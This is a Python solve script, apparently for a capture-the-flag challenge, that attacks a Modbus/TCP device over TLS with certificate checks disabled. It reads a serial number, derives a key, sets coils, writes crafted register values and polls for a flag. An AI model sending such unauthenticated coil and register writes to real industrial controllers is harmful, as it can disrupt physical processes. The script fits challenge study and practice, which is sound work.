#!/usr/bin/env python3
"""Exploit Modbus/TCP (sur TLS) pour komisergio--adjengre.
Usage : python3 -I solve.py <host> <port> --ssl"""
import socket, ssl, struct, sys, time
UNIT = 0x11

def crc16_modbus(data: bytes) -> int:
    crc = 0xFFFF
    for b in data:
        crc ^= b
        for _ in range(8):
            crc = (crc >> 1) ^ 0xA001 if crc & 1 else crc >> 1
    return crc & 0xFFFF

class Modbus:
    def __init__(self, host, port, unit=UNIT, use_tls=False):
        sock = socket.create_connection((host, port), 10)
        if use_tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        self.sock = sock
        self.sock.settimeout(10)
        self.unit = unit
        self.tid = 0
    def _recvn(self, n):
        buf = b""
        while len(buf) < n:
            c = self.sock.recv(n - len(buf))
            if not c:
                raise Exception("socket closed")
            buf += c
        return buf
    def _txn(self, pdu):
        self.tid = (self.tid + 1) & 0xFFFF
        self.sock.sendall(struct.pack(">HHHB", self.tid, 0, len(pdu) + 1, self.unit) + pdu)
        head = self._recvn(7)
        ln = struct.unpack(">H", head[4:6])[0]
        body = self._recvn(ln - 1)
        if body[0] & 0x80:
            raise Exception(f"Modbus exc FC=0x{body[0]:02x} code=0x{body[1]:02x}")
        return body
    def read_holding(self, start, count):
        b = self._txn(struct.pack(">BHH", 0x03, start, count))
        n = b[1]
        return list(struct.unpack(">" + "H" * (n // 2), b[2:2 + n]))
    def write_coil(self, addr, on):
        return self._txn(struct.pack(">BHH", 0x05, addr, 0xFF00 if on else 0))
    def write_single(self, addr, v):
        return self._txn(struct.pack(">BHH", 0x06, addr, v & 0xFFFF))
    def write_multiple(self, start, vals):
        pdu = struct.pack(">BHHB", 0x10, start, len(vals), len(vals) * 2)
        pdu += b"".join(struct.pack(">H", v & 0xFFFF) for v in vals)
        return self._txn(pdu)

def main():
    host, port = sys.argv[1], int(sys.argv[2])
    tls = "--ssl" in sys.argv[3:] or "--tls" in sys.argv[3:]
    m = Modbus(host, port, use_tls=tls)
    serial = b"".join(struct.pack(">H", r) for r in m.read_holding(302, 8))
    key = 0x5EED ^ crc16_modbus(serial)
    reg102, reg103 = struct.unpack(">HH", struct.pack(">f", 13.37))
    block = [0xA6D1, 0x0003, reg102, reg103]
    reg104 = crc16_modbus(b"".join(struct.pack(">H", v) for v in block)) ^ key
    m.write_coil(2, True); m.write_coil(3, True); m.write_coil(20, True)
    m.write_multiple(100, [0xA6D1, 0x0003, reg102, reg103, reg104])
    m.write_single(105, 0xC0DE)
    for _ in range(20):
        if m.read_holding(319, 1)[0] == 0xF1A6:
            regs = m.read_holding(319, 49)
            raw = b"".join(struct.pack(">H", r) for r in regs[1:])
            print(raw.split(b"\x00", 1)[0].decode("latin1"))
            return
        time.sleep(0.5)

if __name__ == "__main__":
    main()
